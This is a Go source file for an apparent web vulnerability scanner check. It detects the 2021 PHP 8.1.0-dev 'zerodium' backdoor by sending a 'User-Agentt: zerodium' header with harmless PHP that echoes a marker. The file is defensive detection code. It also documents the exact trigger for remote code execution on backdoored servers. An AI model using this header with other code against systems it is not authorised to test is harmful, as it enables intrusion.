package apps

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"net/http"
	"strconv"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(PHPBackdoor{}) }

const rulePHPBackdoor = "app.php.zerodium-backdoor"

// PHPBackdoor checks for the backdoor pushed to php-src in March 2021 in
// commits made to look like Rasmus Lerdorf's and Nikita Popov's: a
// User-Agentt header starting "zerodium" has the rest run as PHP. It was
// caught within hours, but builds of 8.1.0-dev from those commits
// (vulhub's among them) run it still.
//
// On a page whose X-Powered-By names PHP/8.1.0-dev, it sends that header
// with code echoing a random marker and a product: both in the page mean
// the code ran. Validated on the backdoored build and PHP 8.1 in
// test/labs/php-backdoor.
type PHPBackdoor struct{}

func (PHPBackdoor) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.php-backdoor",
		Name: "PHP 8.1.0-dev backdoor (zerodium)",
		Description: "On a page served by PHP 8.1.0-dev, sends the backdoor's User-Agentt header with code echoing a " +
			"marker and a product: both in the page mean the backdoor ran it.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "php", "rce"},
		Rules:         []string{rulePHPBackdoor},
	}
}

func (PHPBackdoor) Run(ctx context.Context, env *engine.Env) error {
	var page string
	for _, ex := range pages(env) {
		if strings.Contains(ex.Response.Header.Get("X-Powered-By"), "PHP/8.1.0-dev") {
			page = ex.Request.URL.String()
			break
		}
	}
	if page == "" {
		return nil
	}
	m := make([]byte, 6)
	_, _ = rand.Read(m)
	marker := "yawast" + hex.EncodeToString(m) + "-"
	a, b := airflowFactor(), airflowFactor()
	code := fmt.Sprintf(`echo "%s".(%d*%d);`, marker, a, b)
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, page, nil)
	if err != nil {
		return nil
	}
	req.Header.Set("User-Agentt", "zerodium"+code)
	ex, err := env.HTTP.Do(req)
	want := marker + strconv.FormatInt(a*b, 10)
	if err != nil || !bytes.Contains(ex.Body, []byte(want)) {
		return nil
	}
	ev := ex.Evidence()
	ev.Payload = "User-Agentt: zerodium" + code
	ev.Highlight = want
	ev.Data = map[string]string{"shown": "the page printed the marker and the product the header's code echoes"}
	env.Emit(finding.Finding{RuleID: rulePHPBackdoor, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: page, Method: http.MethodGet, Parameter: "User-Agentt", ParameterIn: "header"},
		Evidence: ev})
	return nil
}
